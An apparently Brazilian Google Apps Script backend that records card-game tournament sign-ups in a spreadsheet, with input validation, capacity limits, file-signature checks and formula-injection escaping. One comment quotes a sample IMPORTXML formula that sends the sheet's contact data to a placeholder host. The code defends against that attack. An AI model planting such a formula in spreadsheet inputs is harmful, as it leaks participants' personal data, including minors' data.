/* ==========================================================================
   Joga Junto — recebe as inscrições do hotsite e grava na planilha.
   Cole este arquivo em Extensões > Apps Script da planilha e publique
   como app da Web (ver README.md).
   ========================================================================== */

var ABA = 'Inscrições';

/* Os únicos torneios em que dá para se inscrever. O corpo do POST vem de fora:
   sem esta lista, qualquer texto entraria na planilha como se fosse torneio. */
var TORNEIOS = ['pokemon-standard', 'one-piece', 'yugioh', 'lorcana', 'riftbound'];

/* Limite de vagas por torneio. ESTA é a lista que vale — o site só mostra,
   quem recusa é aqui. Torneio ausente desta lista = sem limite. */
var LIMITES = {
  'pokemon-standard': 100,  // Lote 1
  'yugioh':            80,
  'one-piece':         24,
  'lorcana':           24,
  'riftbound':         24
};

var CABECALHO = [
  'Data/hora', 'Nome', 'WhatsApp', 'E-mail', 'Nascimento', 'Idade no evento',
  'Responsável', 'ID de jogador', 'Torneios', 'Aceite', 'Comprovante', 'Cancelado'
];

/* O comprovante do Sympla vai para uma pasta do Drive da conta que publicou o
   script; a planilha guarda só o link. A pasta é criada na primeira inscrição. */
var PASTA_COMPROVANTES = 'Joga Junto — comprovantes';
var MAX_COMPROVANTE = 5 * 1024 * 1024;

/* Tipo aceito -> como o arquivo começa de verdade, em hexadecimal. Conferir a
   assinatura é o que impede alguém de mandar um .html se dizendo PNG: o tipo
   declarado vem de fora e vale o que qualquer texto vindo de fora vale. */
var ASSINATURAS = {
  'image/png':       ['89504e47'],
  'image/jpeg':      ['ffd8ff'],
  'image/webp':      ['52494646'],
  'application/pdf': ['25504446']
};

/* -------------------------------------------------------------------------- */
function doGet(e) {
  var acao = (e && e.parameter && e.parameter.acao) || '';
  if (acao === 'vagas') return json({ ok: true, ocupadas: contar(aba()) });
  return json({ ok: true });
}

function doPost(e) {
  var lock = LockService.getScriptLock();
  try {
    // sem o lock, duas inscrições simultâneas passam do limite ou se sobrescrevem
    lock.waitLock(20000);
  } catch (err) {
    return json({ ok: false, erro: 'Muita gente se inscrevendo agora. Tente de novo em instantes.' });
  }

  try {
    var d;
    try {
      d = JSON.parse(e.postData.contents);
    } catch (err) {
      return json({ ok: false, erro: 'Dados inválidos.' });
    }

    // isca anti-robô: humano nunca vê o campo, então nunca o preenche
    if (texto(d.sobrenome)) return json({ ok: true });

    // Sem o unico(), 50 repetições do mesmo id numa inscrição contavam como 50
    // vagas em contar(): duas requisições esgotariam o lote inteiro.
    var torneios = unico(Array.isArray(d.torneios) ? d.torneios.map(texto).filter(String) : []);
    var desconhecidos = torneios.filter(function (t) { return TORNEIOS.indexOf(t) === -1; });
    if (desconhecidos.length) return erro('Torneio desconhecido: ' + desconhecidos.join(', ') + '.');
    var nome  = texto(d.nome);
    var email = texto(d.email);
    var fone  = texto(d.whatsapp);
    var nasc  = texto(d.nascimento);
    var idade = idadeNoEvento(nasc);

    // o navegador já validou, mas este endereço é público: revalidar é obrigatório
    if (nome.length < 3)                      return erro('Nome incompleto.');
    if (!/^\S+@\S+\.\S{2,}$/.test(email))     return erro('E-mail inválido.');
    var so = fone.replace(/\D/g, '');
    if (so.length < 10 || so.length > 13)     return erro('WhatsApp inválido.');
    if (idade === null || idade < 0 || idade > 120) return erro('Data de nascimento inválida.');
    if (idade < 18 && texto(d.responsavel).length < 3) return erro('Falta o nome do responsável.');
    if (!torneios.length)                     return erro('Nenhum torneio escolhido.');
    if (d.aceite !== true)                    return erro('É preciso aceitar o regulamento.');

    var comprovante = conferirComprovante(d.comprovante);
    if (comprovante.erro)                     return erro(comprovante.erro);

    var sheet = aba();
    var ocupadas = contar(sheet);

    // mesma pessoa não ocupa duas vagas do mesmo torneio
    if (jaInscrito(sheet, email, torneios)) {
      return json({ ok: false, erro: 'Este e-mail já está inscrito neste torneio.', ocupadas: ocupadas });
    }

    var lotados = torneios.filter(function (t) {
      return LIMITES[t] && (ocupadas[t] || 0) >= LIMITES[t];
    });
    if (lotados.length) {
      return json({
        ok: false,
        erro: 'Lote esgotado em: ' + lotados.join(', ') + '. Desmarque e tente os outros.',
        ocupadas: ocupadas
      });
    }

    // só agora o arquivo vai para o Drive: inscrição recusada não deixa lixo lá
    var linkComprovante = salvarComprovante(comprovante, nome);

    // celula() em tudo que é texto livre: a planilha executa fórmula ao abrir.
    sheet.appendRow([
      new Date(), celula(nome), celula(fone), celula(email), celula(nasc), idade,
      celula(d.responsavel), celula(d.playerId), celula(torneios.join(', ')), 'Sim',
      linkComprovante, ''
    ]);

    ocupadas = contar(sheet);
    return json({ ok: true, ocupadas: ocupadas });

  } catch (err) {
    return json({ ok: false, erro: 'Erro inesperado. Tente de novo.' });
  } finally {
    lock.releaseLock();
  }
}

/* -------------------------------------------------------------------------- */
/* Devolve { bytes, tipo } ou { erro } — sem tocar no Drive: o arquivo só é
   gravado depois que o resto da inscrição passou. */
function conferirComprovante(c) {
  if (!c || typeof c !== 'object') return { erro: 'Falta o comprovante da inscrição no Sympla.' };

  var tipo = texto(c.tipo);
  if (!ASSINATURAS[tipo]) return { erro: 'O comprovante precisa ser PDF, PNG, JPG ou WebP.' };

  var bytes;
  try {
    bytes = Utilities.base64Decode(String(c.dados || ''));
  } catch (err) {
    bytes = null;
  }
  if (!bytes || !bytes.length) return { erro: 'Não deu para ler o comprovante. Anexe de novo.' };
  if (bytes.length > MAX_COMPROVANTE) return { erro: 'O comprovante passa de 5 MB.' };
  if (!assinaturaConfere(bytes, tipo)) {
    return { erro: 'Esse arquivo não é o PDF ou a imagem que ele diz ser.' };
  }
  return { bytes: bytes, tipo: tipo };
}

function assinaturaConfere(bytes, tipo) {
  var hex = '';
  for (var i = 0; i < 4 && i < bytes.length; i++) {
    // base64Decode devolve bytes com sinal: -1 é 0xff
    hex += ('0' + (bytes[i] & 0xff).toString(16)).slice(-2);
  }
  var aceitas = ASSINATURAS[tipo];
  for (var j = 0; j < aceitas.length; j++) {
    if (hex.indexOf(aceitas[j]) === 0) return true;
  }
  return false;
}

/* Grava o arquivo no Drive e devolve o link. */
function salvarComprovante(checado, nome) {
  var ext = checado.tipo === 'application/pdf' ? '.pdf' : '.' + checado.tipo.split('/')[1];
  // o nome vem de fora: só letras, números e espaço entram no nome do arquivo
  var limpo = nome.replace(/[^\w\s.-]/g, '').trim().slice(0, 60) || 'inscrito';
  var arquivo = pastaDeComprovantes().createFile(
    Utilities.newBlob(checado.bytes, checado.tipo, limpo + ' ' + Date.now() + ext)
  );
  return arquivo.getUrl();
}

function pastaDeComprovantes() {
  var achadas = DriveApp.getFoldersByName(PASTA_COMPROVANTES);
  return achadas.hasNext() ? achadas.next() : DriveApp.createFolder(PASTA_COMPROVANTES);
}

/* -------------------------------------------------------------------------- */
function aba() {
  var ss = SpreadsheetApp.getActiveSpreadsheet();
  var s = ss.getSheetByName(ABA);
  if (s && s.getLastColumn() < CABECALHO.length) {
    s.getRange(1, 1, 1, CABECALHO.length).setValues([CABECALHO]).setFontWeight('bold');
  }
  if (!s) {
    s = ss.insertSheet(ABA);
    s.appendRow(CABECALHO);
    s.getRange(1, 1, 1, CABECALHO.length).setFontWeight('bold');
    s.setFrozenRows(1);
  }
  return s;
}

/* Qualquer coisa escrita na coluna Cancelado tira a inscrição da conta. Vale
   qualquer texto de propósito: quem opera a planilha escreve "sim", um x ou a
   data, e qualquer um dos três funciona. */
function cancelada(linha) {
  return String(linha[CABECALHO.indexOf('Cancelado')] || '').trim() !== '';
}

/* Quantas inscrições cada torneio já tem, sem contar as canceladas. */
function contar(sheet) {
  var n = sheet.getLastRow();
  var out = {};
  if (n < 2) return out;
  var cT = CABECALHO.indexOf('Torneios');
  var vals = sheet.getRange(2, 1, n - 1, CABECALHO.length).getValues();
  for (var i = 0; i < vals.length; i++) {
    if (cancelada(vals[i])) continue;
    var ts = String(vals[i][cT]).split(',');
    for (var j = 0; j < ts.length; j++) {
      var t = ts[j].trim();
      if (t) out[t] = (out[t] || 0) + 1;
    }
  }
  return out;
}

function jaInscrito(sheet, email, torneios) {
  var n = sheet.getLastRow();
  if (n < 2) return false;
  var cE = CABECALHO.indexOf('E-mail') + 1;
  var cT = CABECALHO.indexOf('Torneios') + 1;
  var vals = sheet.getRange(2, 1, n - 1, CABECALHO.length).getValues();
  var alvo = email.toLowerCase();
  for (var i = 0; i < vals.length; i++) {
    if (cancelada(vals[i])) continue;
    // celula() pode ter posto um apóstrofo na frente (e-mail começando com '+')
    if (String(vals[i][cE - 1]).trim().replace(/^'/, '').toLowerCase() !== alvo) continue;
    var ts = String(vals[i][cT - 1]).split(',').map(function (s) { return s.trim(); });
    for (var j = 0; j < torneios.length; j++) {
      if (ts.indexOf(torneios[j]) !== -1) return true;
    }
  }
  return false;
}

/* Idade no primeiro dia do evento, não na data da inscrição. */
function idadeNoEvento(nascimento) {
  var n = new Date(nascimento + 'T00:00:00');
  if (isNaN(n.getTime())) return null;
  var ref = new Date('2027-01-09T00:00:00');
  var i = ref.getFullYear() - n.getFullYear();
  var m = ref.getMonth() - n.getMonth();
  if (m < 0 || (m === 0 && ref.getDate() < n.getDate())) i--;
  return i;
}

/**
 * Os caracteres que fazem a planilha tratar a célula como fórmula. Tabulação e
 * retorno de carro entram porque são ignorados antes do primeiro caractere de
 * verdade — `\t=1+1` é fórmula do mesmo jeito.
 *
 * Mesma regra de backend/src/lib/csv.js, pelo mesmo motivo: aqui o texto também
 * é livre e vem de qualquer pessoa na internet.
 */
var INICIOS_DE_FORMULA = ['=', '+', '-', '@', '\t', '\r'];

/**
 * Um valor seguro para gravar na planilha.
 *
 * Sem isto, alguém se inscreve com o nome
 * `=IMPORTXML("https://malicioso/?d="&CONCATENATE(A1:J99),"//a")` e a fórmula
 * roda quando a organização abre a planilha, mandando para fora os telefones e
 * e-mails de todo mundo — inclusive dos menores e seus responsáveis. O apóstrofo
 * aparece na célula, e é de propósito: é o que neutraliza sem perder o conteúdo.
 */
function celula(v) {
  var t = texto(v);
  return INICIOS_DE_FORMULA.indexOf(t.charAt(0)) !== -1 ? "'" + t : t;
}

function texto(v) { return v == null ? '' : String(v).trim().slice(0, 200); }
function unico(lista) {
  return lista.filter(function (v, i) { return lista.indexOf(v) === i; });
}
function erro(msg) { return json({ ok: false, erro: msg }); }
function json(obj) {
  return ContentService.createTextOutput(JSON.stringify(obj))
    .setMimeType(ContentService.MimeType.JSON);
}
